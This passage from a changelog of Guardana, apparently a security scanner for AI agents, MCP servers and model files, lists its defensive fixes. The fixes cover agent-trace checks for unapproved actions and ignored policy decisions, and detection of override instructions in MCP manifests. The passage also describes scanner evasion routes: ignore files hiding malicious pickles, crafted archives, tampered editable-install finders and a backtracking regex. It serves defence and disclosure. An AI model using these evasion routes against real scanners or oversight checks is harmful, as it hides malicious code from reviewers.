- **The maintainer release workflow refuses existing files with different bytes.** Publishing previously could skip a different file already on PyPI or use Release assets for the reference pack; `scripts/check_pypi_digests.py` now compares built files with PyPI before publishing, and the reference pack uses files built and attested in the same run. Release attachment also refuses an existing asset with different bytes; this changes no package. May now fail: the maintainer release job when a same-named PyPI file or Release asset has different bytes.

### Documentation

- **Readers can now find notes on the [clean-install offline first run](https://guardana.dev/notes/clean-install-offline-first-run) and [customization through published extension points](https://guardana.dev/notes/customization-through-published-extension-points).** Both proofs were run by the maintainer against 1.0.0rc3 ([workflow run](https://github.com/guardana/guardana/actions/runs/38747291852)). The first-run note states the Windows result. Product status and the roadmap now identify which proofs are published.
- **Corrected installation, release and compatibility documentation.** The reference pack install covers PyPI and admission flags; the roadmap corrects rc2/rc3 tense; collector advice uses an existing minor tag and says candidates carry only their exact version tag; the reproducible-builds example uses `1.0.0rc3` with a [green run](https://github.com/guardana/guardana/actions/runs/38378931536); and product status removes undefined internal codes, aligns the engine row with compatibility and removes future promises about collector trends.
- **Documentation describes supported APIs, judge traffic and incomplete scans accurately.** `FEATURES.md` says `doctor` imports an admitted pack and `load_verification` refuses schema-1 runs; `README` counts nine exit codes. The docs clarify that `rule test` sends scripted fixture replies to the profile's judge, and `docs/privacy.md` covers a very small `max_evidence_bytes`. `docs/writing-rules.md` marks `load_yaml_rules` and `read_source` outside the supported surface and names `Registry.load_yaml_rule_dirs`. Secret and MCP manifest scans mark files over the 16 MiB read bound unverified; dependency, model-config and model-card rules record coverage gaps. May now fail: nothing.

### Security

Advisories: [GHSA-623f-ffrj-4pvp](https://github.com/guardana/guardana/security/advisories/GHSA-623f-ffrj-4pvp) (agent-trace analysis), [GHSA-mc76-9p73-q6jm](https://github.com/guardana/guardana/security/advisories/GHSA-mc76-9p73-q6jm) (live probes), [GHSA-pprr-rcp9-vqrp](https://github.com/guardana/guardana/security/advisories/GHSA-pprr-rcp9-vqrp) (artifact scan), [GHSA-2hwj-g86w-95rg](https://github.com/guardana/guardana/security/advisories/GHSA-2hwj-g86w-95rg) (run comparison) and [GHSA-mxcq-5pvq-9f75](https://github.com/guardana/guardana/security/advisories/GHSA-mxcq-5pvq-9f75) (collector and credentials).

- **Consent and approval checks distinguish preceding grants from later ones.** `consent_scope_exceeded` and `unapproved_side_effect` previously accepted later grants; both now check record order and grant times in linear time. Grants in the action's span or earlier-written spans count unless timed after its end; later-written grants count if timed no later than its start, produce a finding after its end, and otherwise leave the check inconclusive. Denied, timed-out and not-requested approvals count wherever recorded. May now fail: `analyze-trace` exits `1` for findings; declines fail the gate under `fail_on.fail_on_inconclusive: true`; exit `2` applies to run errors or when no check reached a verdict. ([GHSA-623f-ffrj-4pvp](https://github.com/guardana/guardana/security/advisories/GHSA-623f-ffrj-4pvp))
- **Policy and handoff checks account for uncertain execution and out-of-order spans.** `policy_decision_ignored` and `handoff_authority_expansion` previously missed some actions written before their decision or handoff; clocks now establish their order, with overlap or missing times inconclusive. Executing a refused action in the decision's span is inconclusive; requesting it there is allowed, while a later message-only request is inconclusive. A delegation without an agent belongs to the receiver when `actor` names it; otherwise, unattributed authority beyond the handoff is inconclusive. May now fail: `analyze-trace` exits `1` for findings; declines fail the gate under `fail_on.fail_on_inconclusive: true`; exit `2` applies to run errors or when no check reached a verdict. ([GHSA-623f-ffrj-4pvp](https://github.com/guardana/guardana/security/advisories/GHSA-623f-ffrj-4pvp))
- **Trace checks expose missing evidence instead of silently passing it.** `consent_scope_exceeded` now needs `delegation` alongside `consent`, and message-only tool calls count as `tools`. `policy_decision_ignored` and `session_as_identity` decline without tools or effects; session-only spans with unknown `mutates` and no executed effect join one decline regardless of other spans. `secret_in_tool_argument` declines once when paired call records lack arguments, while empty arguments count as recorded; consequential effect attempts without a preceding approval also decline once. May now fail: `analyze-trace` exits `1` for findings; declines fail the gate under `fail_on.fail_on_inconclusive: true`; exit `2` applies to run errors or when no check reached a verdict. ([GHSA-623f-ffrj-4pvp](https://github.com/guardana/guardana/security/advisories/GHSA-623f-ffrj-4pvp))
- **Credential checks decline when audience or continuity evidence is incomplete.** `identity_disagreement` previously accepted incomplete credentials; bearer credentials, and credentials with omitted or `other` `kind`, now join one decline naming the spans when audience or callee is missing. Only `api_key`, `basic` and `mtls` credentials may lack an audience. `credential_passthrough` declines once when a credentialed hop lacks a digest beside a credentialed hop across another boundary, and its cost now grows linearly with hops. May now fail: `analyze-trace` exits `1` for findings; declines fail the gate under `fail_on.fail_on_inconclusive: true`; exit `2` applies to run errors or when no check reached a verdict. ([GHSA-623f-ffrj-4pvp](https://github.com/guardana/guardana/security/advisories/GHSA-623f-ffrj-4pvp))
- **OpenTelemetry traces retain recorded messages and expose dropped content.** Messages in span attributes and message events previously displaced one another; both are now kept, with identical messages kept once. A positive `droppedAttributesCount` or `droppedEventsCount` now records an error and makes the run indeterminate by default. `gen_ai.data_source.id` alone no longer invents a retrieval, so it leaves that dimension unrecorded. May now fail: `analyze-trace` exits `2` for dropped content or missing required retrieval coverage. ([GHSA-623f-ffrj-4pvp](https://github.com/guardana/guardana/security/advisories/GHSA-623f-ffrj-4pvp))
- **Trace analysis preserves unreadable records and missing retrieval sources as gaps.** `analyze-trace --write-trace` previously could write an apparently complete trace after read failures; it now writes `truncated: records_lost` in the header, making later analysis of the written trace indeterminate (exit `2`). The `tenant_boundary` contract with `sources:` now declines inconclusively for a retrieval with no recorded source. See the native trace read-refusal entry under Changed — breaking for inputs that must be regenerated. May now fail: `analyze-trace` exits `1` for findings; declines fail the gate under `fail_on.fail_on_inconclusive: true`; exit `2` applies to run errors or when no check reached a verdict. ([GHSA-623f-ffrj-4pvp](https://github.com/guardana/guardana/security/advisories/GHSA-623f-ffrj-4pvp))
- **Unreadable judge answers cannot pass through a confidence threshold.** A judge failure with no readable PASS/FAIL sample previously had confidence low enough for `fail_on.min_confidence` to filter it; it now has confidence 1.0. When only some samples are unreadable, a failure's confidence uses agreement among the readable samples. May now fail: `probe` and `grade` exit `1` when the confidence threshold previously hid the failure. ([GHSA-mc76-9p73-q6jm](https://github.com/guardana/guardana/security/advisories/GHSA-mc76-9p73-q6jm))
- **MCP HTTP probes grade complete responses that answer their request.** SSE handling previously could grade the wrong response; streams are now read event by event, and exactly one response must match the request's JSON-RPC id. No matching response or several matching responses fail the read, and an HTTP body over the read ceiling is refused instead of parsed as a prefix. May now fail: `probe` exits `1` for findings; declines fail the gate under `fail_on.fail_on_inconclusive: true`; exit `2` applies to run errors or when no check reached a verdict. ([GHSA-mc76-9p73-q6jm](https://github.com/guardana/guardana/security/advisories/GHSA-mc76-9p73-q6jm))
- **Authorization discovery accounts for every advertised authorization server.** Later servers previously went unchecked; every address now passes through the address guard, although only the first server is fetched. A refused later address produces a finding, while an unfetched address that passes the guard is inconclusive. `authorization_discovery` and `issuer_identification` also decline for every server after the first. May now fail: `probe` exits `1` for findings; declines fail the gate under `fail_on.fail_on_inconclusive: true`; exit `2` applies to run errors or when no check reached a verdict. ([GHSA-mc76-9p73-q6jm](https://github.com/guardana/guardana/security/advisories/GHSA-mc76-9p73-q6jm))
- **A2A probes decline ambiguous anonymous reads and malformed task pages.** `a2a.caller_identity` previously left some credential-required anonymous reads unclassified; it now declines, naming the method, when the read receives neither a refusal nor an answer. Anonymous `ListTasks` responses are also inconclusive when `tasks` is not a list, `nextPageToken` is not a string, or an empty page names a further page. May now fail: `probe` exits `1` for findings; declines fail the gate under `fail_on.fail_on_inconclusive: true`; exit `2` applies to run errors or when no check reached a verdict. ([GHSA-mc76-9p73-q6jm](https://github.com/guardana/guardana/security/advisories/GHSA-mc76-9p73-q6jm))
- **MCP manifest checks examine tool names, schema keys and tools without descriptions.** Those surfaces previously escaped some checks; tool names now receive hidden-character and override-instruction checks, schema keys are scanned alongside values, and tools without descriptions are recognised. A UTF-8 byte order mark no longer prevents reading a manifest, and a pin entry that is not a non-empty string makes the manifest rule inconclusive. May now fail: `scan` and `probe` exit `1` for findings; declines fail the gate under `fail_on.fail_on_inconclusive: true`; exit `2` applies to run errors or when no check reached a verdict. ([GHSA-mc76-9p73-q6jm](https://github.com/guardana/guardana/security/advisories/GHSA-mc76-9p73-q6jm))
- **Secret detection recognises collector keys, and corrected scan and redaction patterns run in linear time.** Collector keys previously escaped detection and redaction; `hardcoded_secret` now reports committed `gdn_<12 hex>_<secret>` keys, and evidence redaction masks them. The private-key file pattern, e-mail redaction and two further scan patterns now run in time linear in the input; private-key and e-mail matches are unchanged. May now fail: `scan` exits `1` for a committed collector key. ([GHSA-pprr-rcp9-vqrp](https://github.com/guardana/guardana/security/advisories/GHSA-pprr-rcp9-vqrp))
- **Dependency advisory matching follows package and version semantics.** Exact pins now use PEP 440 equality, including equivalent spellings and local labels matching public releases; `===` remains literal, and an advisory version PEP 440 cannot parse matches only identical text. Names use PEP 503, wildcard advisories no longer match longer package names, and `<V`/`>V` exclude pre-/post-releases of `V` as PEP 440 requires. Previously, these differences could hide affected versions or flag different packages. May now fail: `scan` exits `1` for a newly matched vulnerable pin. ([GHSA-pprr-rcp9-vqrp](https://github.com/guardana/guardana/security/advisories/GHSA-pprr-rcp9-vqrp))
- **Dependency, provenance and model-configuration checks retain unread files as coverage gaps.** `malicious_dependency`, `provenance` and `remote_code_config` previously could leave incomplete reads unaccounted for; unreadable files and files read only to the 16 MiB bound now make the scan indeterminate. `hardcoded_secret` still reads every text file, including large data files, and it and `mcp_tool_poisoning` retain incomplete reads as unverified results that gate under `fail_on_inconclusive`. May now fail: `scan` exits `2` for the newly recorded coverage gaps. ([GHSA-pprr-rcp9-vqrp](https://github.com/guardana/guardana/security/advisories/GHSA-pprr-rcp9-vqrp))
- **Dependency checks read Pipfile pins and conda YAML package lists.** Previously missed declarations are now read from JSON `Pipfile.lock` sections `default` and `develop`, and from `Pipfile` declarations such as `pkg = "==V"`. `environment.yml`, `environment.yaml`, `conda.yml` and `conda.yaml` now supply pip pins, including YAML list entries under `- pip:` and `- pkg`. Packages named by an advisory at every version are reported even when those list entries are unpinned. May now fail: `scan` exits `1` for affected dependencies in these files. ([GHSA-pprr-rcp9-vqrp](https://github.com/guardana/guardana/security/advisories/GHSA-pprr-rcp9-vqrp))
- **Plaintext URL checks examine the host after userinfo.** Userinfo previously could be mistaken for the host; the actual host now determines the result, and an unparseable authority is reported. May now fail: `scan` exits `1` for a plaintext URL whose host was previously misread. ([GHSA-pprr-rcp9-vqrp](https://github.com/guardana/guardana/security/advisories/GHSA-pprr-rcp9-vqrp))
- **Pack locking refuses ambiguous pack names.** Duplicate names previously allowed a lock check to accept an ambiguous selection; `pack lock`, including `--check`, now refuses two installed packs with one name and a lock that names one pack twice. Remove duplicate installations or duplicate lock entries before retrying. May now fail: `pack lock` exits `2` for duplicate installed names or `3` for duplicate lock entries. ([GHSA-pprr-rcp9-vqrp](https://github.com/guardana/guardana/security/advisories/GHSA-pprr-rcp9-vqrp))
- **`diff` marks a comparison incomplete when either run verified nothing.** A run whose executed rules all declined previously could participate in a clean comparison; either run having that outcome now makes the comparison incomplete. May now fail: `diff` exits `2` where it returned `0`. ([GHSA-2hwj-g86w-95rg](https://github.com/guardana/guardana/security/advisories/GHSA-2hwj-g86w-95rg))
- **Saved-run readers enforce the current schema's required keys and channel lengths.** Incomplete current-schema documents previously could load as valid runs; missing required channels, `scope` or run-block keys, and channel lengths that disagree with `result_summary`, are now refused. Older schemas are unchanged. May now fail: `run inspect` and `run migrate` exit `3` for these documents; `diff` exits `2` because the comparison could not be made. ([GHSA-2hwj-g86w-95rg](https://github.com/guardana/guardana/security/advisories/GHSA-2hwj-g86w-95rg))
- **`diff` gates on newly unwaived static findings at an existing location.** Previously, replacement evidence or additional findings could pass unnoticed. When both runs record file scopes, a rule-and-file location now yields `appeared` for a rising count with more unwaived findings, or new unwaived evidence at an unchanged count. A falling count stays `count_changed` and does not gate; differences hidden by the evidence remain indistinguishable. May now fail: `diff` exits `1` for these newly recognised findings. ([GHSA-2hwj-g86w-95rg](https://github.com/guardana/guardana/security/advisories/GHSA-2hwj-g86w-95rg))
- **Truncated evidence retains a fingerprint of the whole redacted text.** Findings differing only past the evidence bound previously could share a fingerprint. A truncated summary now ends with `… [truncated: evidence exceeded N bytes; <12 hex digest of the whole redacted text>]`, keeping those findings distinguishable. May now fail: `scan --baseline` exits `1` when a waiver for one finding no longer covers another that differs only past the evidence bound. ([GHSA-2hwj-g86w-95rg](https://github.com/guardana/guardana/security/advisories/GHSA-2hwj-g86w-95rg))
- **The collector distinguishes run ids across environments.** A run stored under one environment previously could make a submission under another look like a duplicate; run ids are now unique per project and environment. Run `guardana-collector migrate` after upgrading to apply migration 0008. May now fail: nothing. ([GHSA-mxcq-5pvq-9f75](https://github.com/guardana/guardana/security/advisories/GHSA-mxcq-5pvq-9f75))
- **Collector identities do not merge bare redaction placeholders across runs.** With `hash_identifiers: false`, a placeholder-only location previously could merge findings and let one waiver cover another run. Such a finding now receives an identity bound to its run, so neither merging nor waiver coverage crosses runs. May now fail: nothing. ([GHSA-mxcq-5pvq-9f75](https://github.com/guardana/guardana/security/advisories/GHSA-mxcq-5pvq-9f75))
- **The collector redacts its own key format on ingest.** Submitted evidence previously could retain a `gdn_` collector key; the ingest redactor now masks that pattern before storage. May now fail: nothing. ([GHSA-mxcq-5pvq-9f75](https://github.com/guardana/guardana/security/advisories/GHSA-mxcq-5pvq-9f75))
- **Malformed connection and reporter URLs keep credentials out of error messages.** Passwords containing unencoded `#` or `?` previously could escape masking in malformed `GUARDANA_DATABASE_URL` errors or unreadable `--reporter` URLs. Database connection errors now mask those passwords, and reporter URL refusals carry no userinfo. May now fail: nothing. ([GHSA-mxcq-5pvq-9f75](https://github.com/guardana/guardana/security/advisories/GHSA-mxcq-5pvq-9f75))
- **Collector submissions identify a probed stdio server by its reference.** The source label previously used the command line, which could expose credentials; submissions now use the server's ref. May now fail: nothing. ([GHSA-mxcq-5pvq-9f75](https://github.com/guardana/guardana/security/advisories/GHSA-mxcq-5pvq-9f75))
- **Collector finding commands accept only literal hexadecimal prefixes.** `finding status` and `finding waive` previously accepted prefixes outside that form; both now require a non-empty hex prefix, optionally preceded by `sha256:`, and match it literally. Supply a valid finding prefix before retrying. May now fail: `finding status` and `finding waive` exit `3` for invalid prefixes. ([GHSA-mxcq-5pvq-9f75](https://github.com/guardana/guardana/security/advisories/GHSA-mxcq-5pvq-9f75))

## [1.0.0rc3] - 2026-10-13 — the third release candidate

### Added

- **You can check that a PyPI release matches its tag's build byte for byte.** Run `scripts/reproduce_release.py VERSION --source <checkout of the tag>` from a current checkout. It rebuilds every package under `packages/` and the reference pack as the release workflow does (`uv build` per directory under Python 3.12, without inherited `SOURCE_DATE_EPOCH` or `UV_*` settings). It downloads each published file through PyPI's JSON API and rejects downloads whose sha256 differs from the API's digest. It then compares every file byte for byte. Each file is reported as `REPRODUCES`, `DIFFERS` with the first difference (a missing or added member, differing member bytes, an archive timestamp or permission, a `RECORD` entry), or `NOT CHECKED` with a reason. A reference pack version the release did not publish is `NOT PUBLISHED`. Only a full match exits `0`; an unexpected script error exits `2`. `.github/workflows/reproducibility.yml` runs the check with read-only access after each successful release workflow run and on demand. A version PyPI does not yet list is `NOT CHECKED`, never a pass. A download larger than 1 GiB is `NOT CHECKED`. Difference analysis stops after expanding 256 MiB, so a compressible archive cannot exhaust memory before its file gets an outcome. Each package and example package, including the reference pack, now pins its build backend exactly (`hatchling==1.32.4`, the version named in the published `1.0.0rc1` and `1.0.0rc2` wheels' `WHEEL` file). Rebuilds therefore use the release's backend rather than the newest version. `docs/reproducible-builds.md` explains how to run the check and read its results. Running `uv run --no-project python scripts/reproduce_release.py 1.0.0rc1 --source <checkout of v1.0.0rc1>` reported every `1.0.0rc1` file as `REPRODUCES`. The same check against a checkout of v1.0.0rc2 reported every `1.0.0rc2` file as `REPRODUCES`.

### Changed — breaking

- **The collector's `/docs`, `/redoc` and `/docs/oauth2-redirect` routes now return `404`.** FastAPI's default viewers loaded scripts, styles, fonts and an icon from cdn.jsdelivr.net, fonts.googleapis.com and fastapi.tiangolo.com in the reader's browser. This contradicted the promise that Guardana contacts only destinations a run names. `/openapi.json` remains public. To browse it, download the document and open it in a locally installed OpenAPI viewer ([HTTP API](docs/usage-collector.md#the-http-api)). Tests now check every HTML page the collector serves for external-host references; none are allowed.
- **A `rules.include` pattern that matches no registered rule refuses the command with exit `3`.** A misspelled pattern beside a correct one, such as `guardana.supply_chain.code_executon` next to `guardana.supply_chain.code_execution`, used to select only the correctly spelled rule. A scan could therefore print `No findings` and exit `0` without the coverage the profile requested. Every pattern is now checked against every rule the command registers: built-in and installed rules, `rules.paths` and `--rules`, and rules passed to `Verifier`. Assertions of every contract under `contracts:` or given to `analyze-trace` with `--contract` also count, regardless of their AI system. This lets one profile serve `scan`, `probe` and trace runs of several systems. All of this happens before exclusions, target kind, safety limits or capabilities narrow the selection. `scan`, `probe`, `grade`, `monitor`, `analyze-trace`, `baseline`, `recipe` and every `plan` refuse before any rule runs, anything is sent or `probe` starts an MCP server. They name each unmatched pattern once. `config validate`, `config explain` and `doctor --profile` fail on the same profile instead of calling it valid. They check the rules the profile names: built-in and installed rules its `plugins:` trust admits, `rules.paths` and its contracts. They cannot see rules loaded only with `--rules` or contracts named only by `--contract`; list them under `rules.paths` and `contracts:` to validate them: `error: rules.include contains unmatched patterns: "…" — check the spelling and registered rules.` No `fail_on_*` setting relaxes this check. `Verifier` raises `ProfileError` and returns no `Verification`. **Pipelines that passed can now fail:** a profile whose every include pattern matched nothing used to run no rule and exit `2`; it now exits `3`. A bare prefix such as `guardana.supply_chain` was never a prefix match and is now refused; write `guardana.supply_chain.*`. A pattern naming only rules of a plugin pack that `plugins:` does not admit is also refused. Correct such patterns, or load the rules they name, before upgrading. The bare `*` default is unaffected. A selection that exclusions or target kind narrow to nothing still exits `2` (`plan`: `3`).
- **A scanned target's own `.guardanaignore` can no longer exclude a file a model loader reads.** The file ships with the target, so whoever controlled the repository could list `*.pkl` in it and a scan of a pickle that calls `os.system` printed `No findings` and exited `0`; the exclusion was recorded only in the saved run's `scope.excludes`. Every file the inventory counts as a model (pickle, PyTorch, Keras, ONNX, safetensors, GGUF, NumPy and SavedModel files, an unzipped Keras model's `config.json` and `metadata.json`, a `.bin` whose first bytes name a model container), every archive or compressed file whatever its name (`.zip`, `.tar`, a compressed tar, and names ending in `.gz`, `.xz`, `.bz2` and the other codec suffixes the pickle scan opens), and, beside a model or a tokenizer, every `*config.json`, `chat_template.json`, chat template (`additional_chat_templates/` included) and `keras_metadata.pb` is now scanned whatever `.guardanaignore` says, including beneath a directory it excludes; a link is judged by its name, so a `model.pkl` linked to a `.txt` is read. A tokenizer's chat template and a Hub kernel reference in `config.json` run on load as surely as a pickle does, which is why they are kept with the model. Each such file is named under `Scope` in the terminal (the first ten, then a count) and in the saved run's `scope.kept_models` with the pattern that matched it, and every pattern the ignore file applied is named there too, with the file it came from (`scope.excludes[].file`). `.guardanaignore` still excludes ordinary files, source code and notebooks. **Pipelines that passed can now fail:** a model file a target's `.guardanaignore` hid is now read, so a finding fails the run and a model no rule reads leaves it `indeterminate` (exit `2`). This stricter outcome is intended. To leave such a file out, list it in the profile's `rules.paths_exclude`, the policy the person running the scan chose; a dataset archive the ignore file used to hide is now listed, and one past the archive bounds is reported not scanned until the profile excludes it. A directory the ignore file excludes is now walked for model files, so a tree whose ignore file excluded a large directory takes longer to list. Run schema 18 adds these fields; a schema-17 run migrates with no kept model, its skipped directories unsearched and every exclude's file unknown ([saved runs](docs/usage-run.md#the-document)).

### Changed

- **The reference pack is now version `0.1.2`.** Its README and pinned build backend changed after `1.0.0rc2` attached reference pack `0.1.1` to its GitHub Release. Each changed pack gets a new version so different archives never share a version.

### Fixed

- **`plan scan`, `plan probe`, `plan grade`, `config explain`, `target inspect` and `run inspect` refuse unsupported output formats with exit `3` before reading configuration or a saved run, or starting command work.** Their help lists only `human` and `json`, so requesting SARIF or JUnit cannot silently produce human output or contact an endpoint.
- **The custom-rule example reports files it cannot read instead of hanging, truncating or decoding lossily.** `_read_guarded()` refuses non-regular files (FIFOs, sockets, directories), reports files larger than 256 KiB as inconclusive instead of scanning a prefix, and decodes strict UTF-8 instead of dropping undecodable bytes.
- **A backtracking `regex` pattern can no longer hang a run.** Each search runs in a worker process started once and reused for every reply. After 2 seconds, the search stops and its worker is replaced for the next reply. The verdict is `inconclusive` ("regex search exceeded 2 s; not evaluated"). With `fail_on_inconclusive` on, the run ends `indeterminate` (exit `2`) instead of waiting. Replies over 65,536 characters remain `inconclusive`. The worker stops when the evaluator is closed or garbage-collected, or when the run exits, including after an interrupt.
- **`scripts/check_repo_settings.py` reports the tag ruleset as present only when it provably covers every release tag.** It tried two sample tags, so a ruleset that left out `refs/tags/v1.0.0rc*` read as present while candidate tags stayed unprotected. It now tries final, moving, pre-, post- and development release tags, and reports an include narrower than `refs/tags/v*` or an exclude that reaches into it as `NOT CHECKED`.
- **A file name no longer decides whether a command may replace or remove a file it reads.** `scan` let a report replace a scanned recording named `<name>.exchanges.jsonl`, treating the suffix as proof it held a saved run's exchanges. Such a scan now exits `3` and writes nothing, as for any other scanned file. A scanned sidecar is exempt only when a saved run beside it records its exact bytes. Writing a report at `--output` (`scan`, `probe`, `grade`, `analyze-trace`, `import-observations`, `run migrate`, and an installed format that fails) removed any adjacent `<stem>.exchanges.jsonl` as an earlier run's exchanges, even when no run had been saved there. It now removes the sidecar only when the saved run it replaces records that sidecar's digest; otherwise it keeps the file with `warning: kept …`. `probe --keep-exchanges` likewise overwrote such a file with its own exchanges. It now exits `3` before sending anything unless the run saved at `--output` records the file there, and checks again before writing. It writes exchanges whole, so it never truncates a hard link elsewhere. `Verification.save(path)` shares this rule with the CLI, including the `run`/`run.json` pair. It keeps an unrecorded sidecar with a `UserWarning` and raises `FileExistsError` instead of keeping exchanges over it. It writes the exchanges before the document, each whole, and restores earlier exchanges if writing the document fails. A failed save therefore no longer leaves a document recording exchanges beside a missing or stale sidecar that `load_verification` reads as passed. `analyze-trace --write-trace` checked only command-line paths, so it could load a rule in a `--rules` directory, a contract in a `--contract` directory, or a file named by the profile (`rules.paths`, `contracts:`, `calibrations:`, a judge's `adapter`) and then overwrite it with the trace. Each case now exits `3` before any rule loads or runs.
- **A profile's `custom_patterns` can no longer stall a run after its checks finish, and never release text they failed to search.** They ran on the main thread with no time limit, so a pattern like `(a+)+$` over a long run of `a` backtracked for as long as it liked. Each pattern now runs in the same kind of worker process, for at most 2 seconds per text and on texts of at most 16 Mi characters. Missing either bound fails the redaction: the command names the entry and the bound it missed, writes or sends nothing, and exits `5`, or `4`, `6` or `7` when the run had already stopped.
- **An MCP stdio server can no longer hold a probe past its timeout by not reading its input.** Answers to the server's own requests were written with a blocking write and repeated the request's id as sent, so a server that sent a 200,000-character id and stopped reading kept the probe waiting until it exited. Writes now share the request's deadline, and a server request whose id is not an integer or a string of at most 256 characters makes the reply unreadable (exit `4`).
- **Trace read ceilings now count the bytes in the file.** Blank lines and whitespace-only lines did not count toward the 64 MiB ceiling, and both ceilings counted characters, so a trace could be read well past them. Every byte read now counts, line endings included, and records are measured in UTF-8; a trace over a ceiling is `truncated`, so a rule that found nothing reports `inconclusive`.
- **An agent run's history bound now counts the tool calls it re-sends.** Only message text was counted, so tool-call arguments could grow the history past 8 MiB while the run read as complete. Names, ids and arguments now count, and a history over the bound truncates the run before it is sent.
- **`run inspect`, `run migrate`, `diff`, `grade`, `analyze-trace`, `trace inspect` and `import-observations` no longer wait on a FIFO, and a saved run of any size is no longer read whole.** A FIFO with no writer blocked the command, and a saved run was read whole before anything was checked. Saved runs, the exchanges kept beside them, recordings, traces and observation files are now read only from a regular file, opened without waiting; a saved run over 256 MiB is refused before it is parsed. Each is the command's unreadable-input outcome: exit `2` for `diff`, `3` for the others; `run migrate` copies no exchanges it cannot read and says so.
- **A reporter's `sent_secrets()` hook now runs inside the delivery deadline.** It was read after the timed delivery, so a slow hook could exceed the deadline and a blocked one hung the command. It now runs on the delivery's thread, within the same deadline; a delivery that overruns it is `unknown`.
- **A model file swapped for a FIFO after its name was checked can no longer block a scan.** The file is opened without waiting and judged by the descriptor it opened.
- **A `min_confidence` of `true` or `false` is refused when the profile loads.** YAML `true` was read as `1.0` and hid every finding below full confidence from the gate. A boolean, or text that is not a finite number, now exits `3`; a quoted number such as `"0.8"` still loads as that number.
- **An editable install's source pin now includes the `.pth` files and setuptools finders that make it importable.** Previously, only the source directory was pinned, so `recipe run` accepted changed finders, changed `.pth` lines, or packages mapped elsewhere in the tree. The digest now includes the content of every `.pth` file and `__editable__…finder.py` listed in its `RECORD`, plus each package and mapped path relative to the source directory. Where those files name the source directory's absolute path, followed by a path separator, a quote or a line end, it is pinned as a placeholder, so moving the project and installing it editable again keeps the pin; a `.pth` line written relative to the environment is pinned as written. Bytecode in `__pycache__/` that Python would load in place of a finder leaves the install unpinned unless it is what the finder compiles to. Every editable digest changes once, including an install that lists no `.pth` file or finder, and its file count includes those files. They count toward the 20,000-file and 256 MiB bounds, and one larger than 64 KiB leaves the install unpinned with the file named, unread. Run `guardana recipe lock` again for an older lock. Other digests do not change.
- **Pinning an editable install no longer hangs on a FIFO in its directory, and never hashes a file past the size it was counted at.** `recipe lock` and `recipe run` checked the directory's file and byte bounds against sizes read while listing it, then opened each file and hashed it to its end. A FIFO counted as zero bytes and blocked the pin until a writer appeared, and a file that grew after the listing was hashed in full, beyond the bounds. Each file is now opened without blocking and must still be the regular file listed, at the size listed; no byte past that size is read. A file in the directory that is not a regular file (a FIFO, a device, a socket), or that changes between listing and hashing, leaves the distribution unpinned with the file named. Digests do not change.
- **An editable install whose setuptools finder runs code of its own, or whose `.pth` file starts with a byte order mark, no longer stays pinned; bytecode is checked against the source as it was hashed.** A `.pth` file imports its finder, which runs the whole module, but only the finder's `MAPPING` and `NAMESPACES` tables were read, so a finder that added a mapping or a `sys.path` entry, or imported a module, after those tables loaded code the pin never saw. A finder is now read only when it is the template a setuptools release 64.0.0 through 84.0.0 writes, with only its mapping, namespaces and own name filled in and its paths absolute; a finder whose path hook names a directory, or whose paths are relative and so resolve against the working directory, leaves the install unpinned, and a template Guardana does not know says so. A `.pth` file was read without skipping a UTF-8 byte order mark, which `site` skips, so an `import` line behind one was taken for a path; it is now read as `site` reads it. Bytecode Python would load in place of a pinned source was compared with the source read again, which could differ from the bytes hashed, and was read without counting toward the 256 MiB bound and with an open that a FIFO swapped in could block; it is now compared with the bytes hashed, counted toward the bound, and opened without blocking. A `.pth` file imports its finder by name, so a package, extension module or other module of that name beside the finder, or earlier on `sys.path`, ran in its place while the pin still held; such a file, or an archive earlier on `sys.path` or a path inside one, now leaves the install unpinned, named. Reading `direct_url.json`, `RECORD` and `entry_points.txt` no longer blocks on a FIFO or reads past 64 MiB, and a source file too deeply nested to parse, a `RECORD` row too long for Python's CSV reader or an `entry_points.txt` that does not parse leaves the distribution unpinned instead of ending `recipe lock` and `recipe run` with a traceback.
- **`pickle_opcode` now reports a pickle that names a callable by an extension-registry code as unscanned wherever a loader reads one.** `EXT1`, `EXT2` and `EXT4` import whatever the loading process registered under that code, and the file does not identify it; CPython's unpickler accepts them in a stream of any protocol, with or without a `PROTO` opcode. A raw `.pkl` was already reported unscanned unless it imported a callable before the code, but the same bytes passed as clean inside a zip (a torch checkpoint's `data.pkl`, a model in a plain `.zip`, an object array in a `.npz`), inside a tar or a legacy `storages` or `tensors` member, as a `.bin`, `.sav`, `.p` or `.model`, in the pickles a legacy `torch.save` file holds after its magic number, or as a second pickle after a complete one. Each now produces an unscanned result, naming the member inside an archive, and an `unexamined_component` shortfall, beside any callable found before the code; with no such callable the scan exits `2`. A code counts from the first byte of a file or member named as a pickle, in the four pickles `torch.load` unpickles after a first pickle returning the legacy magic number, in a file or member named `.bin`, `.sav`, `.p` or `.model` whose stream goes on to a clean STOP, calls what the code named, or imports a callable after the code, and wherever a pickle opens with a `PROTO` opcode of any protocol, which also makes an unnamed plain-`.zip` member starting with protocol 0 or 1 read at all. It stays data, since no loader unpickles it there, in a tensor storage beside a checkpoint's `data.pkl`, a numeric array, everything after those four pickles in a file whose first pickle returns the magic number, whatever it is named, a member named as no model, and after a complete pickle without a `PROTO` opcode; a code of zero or below, which an unpickler refuses, stays quiet everywhere.
- **`pickle_opcode` and `keras_lambda` check an archive's listing before opening it.** `zipfile` and `tarfile` read a zip's central directory and a tar's extended and sparse headers in full before any member bound applies. A small crafted archive could therefore cost seconds and hundreds of megabytes to list. A zip (including a `.keras`) is now refused above 100,000 entries declared in its end records (ZIP64 included) or counted in its directory, or with a central directory over 25,600,000 bytes. A tar is refused above 100,000 members or the other tar bounds in `docs/usage-scan.md`. Sparse members within the bounds are read. A tar that makes `tarfile` raise `IndexError`, or whose headers reach past the file's end, is reported as malformed or refused instead of erroring the rule. A ZIP64 locator naming an offset past the file's end is not followed. A refused archive is reported not scanned with its reason and an `unexamined_component` shortfall (exit `2`). Each archive is listed from the same open file used to check its bounds; zip end records and local headers are compared from that file too. Replacing the file on disk between checks cannot bypass them. A plain archive over 100,000 entries is now reported not scanned even if it holds no model; exclude it with `rules.paths_exclude`.
